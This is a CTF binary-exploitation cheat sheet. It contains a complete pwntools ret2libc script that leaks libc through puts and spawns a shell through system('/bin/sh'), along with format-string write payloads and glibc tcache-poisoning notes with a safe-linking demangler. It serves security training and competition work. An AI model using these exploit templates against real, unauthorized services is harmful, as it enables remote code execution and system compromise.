# Binary Exploitation (Pwn) Master Playbook

This reference provides exact memory layouts, gadget strategies, and pwntools patterns for user-space CTF challenges.

## 1. Stack Exploitation Checklist
- **Checksec inspection**:
  ```bash
  checksec --file=chall
  ```
- **Finding offset**:
  - In GDB-pwndbg: `cyclic 200`, run, paste string, `cyclic -l <faulting_address>`.
- **Stack Alignment Notice**:
  On x86_64, standard glibc functions (especially `printf`, `system`, and `do_system`) use SIMD instructions (`movaps`) requiring `$rsp` to be 16-byte aligned before `call`. If your exploit crashes inside `do_system`, add a single `ret;` gadget before your ROP chain!

## 2. Ret2Libc Pattern (x86_64)
```python
from pwn import *

context.arch = 'amd64'
p = process('./chall') # or remote('host', port)
elf = ELF('./chall')
libc = ELF('./libc.so.6')

rop = ROP(elf)
POP_RDI = rop.find_gadget(['pop rdi', 'ret'])[0]
RET = rop.find_gadget(['ret'])[0]

# Stage 1: Leak GOT address
offset = 72
payload1 = flat({
    offset: [
        POP_RDI,
        elf.got['puts'],
        elf.plt['puts'],
        elf.symbols['main']
    ]
})
p.sendline(payload1)
p.recvuntil(b'output\n')
leaked_puts = u64(p.recv(6).ljust(8, b'\x00'))
libc.address = leaked_puts - libc.symbols['puts']
log.success(f"Libc base: {hex(libc.address)}")

# Stage 2: Spawn Shell
payload2 = flat({
    offset: [
        RET, # 16-byte stack alignment
        POP_RDI,
        next(libc.search(b'/bin/sh\x00')),
        libc.symbols['system']
    ]
})
p.sendline(payload2)
p.interactive()
```

## 3. Format String Exploitation
- **Leak**: `%p.%p.%p...` or positional `%7$p`.
- **Arbitrary Write**: `%<value>c%<offset>$n` (or `$hn` for 2 bytes, `$hhn` for 1 byte).
- **Pwntools `fmtstr_payload`**:
  ```python
  def exec_fmt(payload):
      p = process('./chall')
      p.sendline(payload)
      return p.recvall()
  autofmt = FmtStr(exec_fmt)
  offset = autofmt.offset
  writes = {elf.got['exit']: elf.symbols['win']}
  payload = fmtstr_payload(offset, writes)
  ```

## 4. Modern Glibc Heap Exploitation (2.27 - 2.35)
- **Tcache Poisoning**:
  Tcache singly linked list: `chunk -> next`. In glibc < 2.32, `next` is stored in plaintext. In glibc >= 2.32, pointer mangling / safe linking is active:
  $$\text{mangled} = (\text{pos} \gg 12) \oplus \text{real\_ptr}$$
  To demangle:
  ```python
  def decrypt(cipher):
      key = 0
      for i in range(1, 6):
          bits = 64 - 12 * i
          if bits < 0: bits = 0
          key = ((cipher ^ (key >> 12)) >> bits) << bits
      return cipher ^ (key >> 12)
  ```
- **Targets for Overwrite**:
  - glibc <= 2.33: `__free_hook`, `__malloc_hook`.
  - glibc >= 2.34: hooks removed. Target `_IO_list_all` (FSOP / House of Apple / House of Emma), thread local storage (TLS) stack canary, or return address on the stack via `environ` leak (`libc.symbols['environ']`).
